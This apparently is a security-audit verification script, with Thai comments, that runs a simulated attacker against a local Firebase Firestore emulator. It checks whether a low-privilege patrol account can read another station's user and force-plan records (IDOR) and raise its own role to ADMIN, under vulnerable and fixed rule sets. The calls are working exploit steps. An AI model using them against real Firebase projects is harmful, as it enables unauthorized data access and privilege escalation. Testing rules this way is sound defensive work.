// "ผู้โจมตีสด" ต่อ emulator ที่กำลังรันอยู่ — ทำงานในนามสิทธิ์ต่ำสุด (PATROL_MOBILE, สถานี MUEANG)
// เลียนแบบ PoC ที่รันใน DevTools Console ของแอปจริง แต่ยิงเข้า emulator แทน (ปลอดภัย)
//
// ผลลัพธ์ขึ้นกับชุดกฎที่ emulator โหลดอยู่:
//   เปิดด้วย  npm run emu:vuln   -> การโจมตี "สำเร็จ" (ช่องโหว่เปิด)
//   เปิดด้วย  npm run emu        -> "permission-denied" (แก้แล้ว)
// แล้วรัน:  npm run attack
//
// สคริปต์นี้ seed ข้อมูลเหยื่อให้เองก่อนโจมตี จึงรันซ้ำได้

import { initializeTestEnvironment } from '@firebase/rules-unit-testing';
import { doc, getDoc, updateDoc } from 'firebase/firestore';
import { seed, UID, STATION_B } from './seed-data.mjs';

const env = await initializeTestEnvironment({
  projectId: 'demo-191',
  firestore: { host: '127.0.0.1', port: 8080 },
});

await seed(env); // ให้แน่ใจว่ามีข้อมูลเหยื่ออยู่

const attacker = env.authenticatedContext(UID.A_patrol).firestore(); // PATROL_MOBILE @ MUEANG
const line = (s) => console.log(s);

line('');
line('==================================================================');
line('  ผู้โจมตี: ' + UID.A_patrol + '  (role=PATROL_MOBILE, station=MUEANG)');
line('==================================================================');

// ---- F-01 IDOR: อ่าน users ของสถานี B (MAESAI) ----
try {
  const snap = await getDoc(doc(attacker, 'users', UID.B_patrol));
  if (snap.exists()) {
    const d = snap.data();
    line('F-01 อ่าน users สถานี B : 🔴 รั่ว -> role=' + d.role + ' station=' + d.station + ' name=' + d.name);
  } else {
    line('F-01 อ่าน users สถานี B : (ไม่พบเอกสาร)');
  }
} catch (e) {
  line('F-01 อ่าน users สถานี B : 🟢 ถูกปฏิเสธ (' + e.code + ')');
}

// ---- F-01 IDOR: อ่าน forcePlan ของสถานี B ----
try {
  const fp = await getDoc(doc(attacker, 'forcePlan', STATION_B));
  line('F-01 อ่าน forcePlan[' + STATION_B + '] : ' + (fp.exists() ? '🔴 รั่ว -> ' + JSON.stringify(fp.data()) : '(ไม่พบ)'));
} catch (e) {
  line('F-01 อ่าน forcePlan[' + STATION_B + '] : 🟢 ถูกปฏิเสธ (' + e.code + ')');
}

// ---- F-02 Privilege escalation: ยกตัวเองเป็น ADMIN ----
try {
  await updateDoc(doc(attacker, 'users', UID.A_patrol), { role: 'ADMIN', active: true });
  line('F-02 ยกตัวเองเป็น ADMIN   : 🔴 สำเร็จ (ช่องโหว่เปิด)');
} catch (e) {
  line('F-02 ยกตัวเองเป็น ADMIN   : 🟢 ถูกปฏิเสธ (' + e.code + ')');
}

line('==================================================================');
line('🔴 = โจมตีสำเร็จ (กฎ vuln)   🟢 = ถูกปฏิเสธ (กฎ fixed)');
line('');

await env.cleanup();
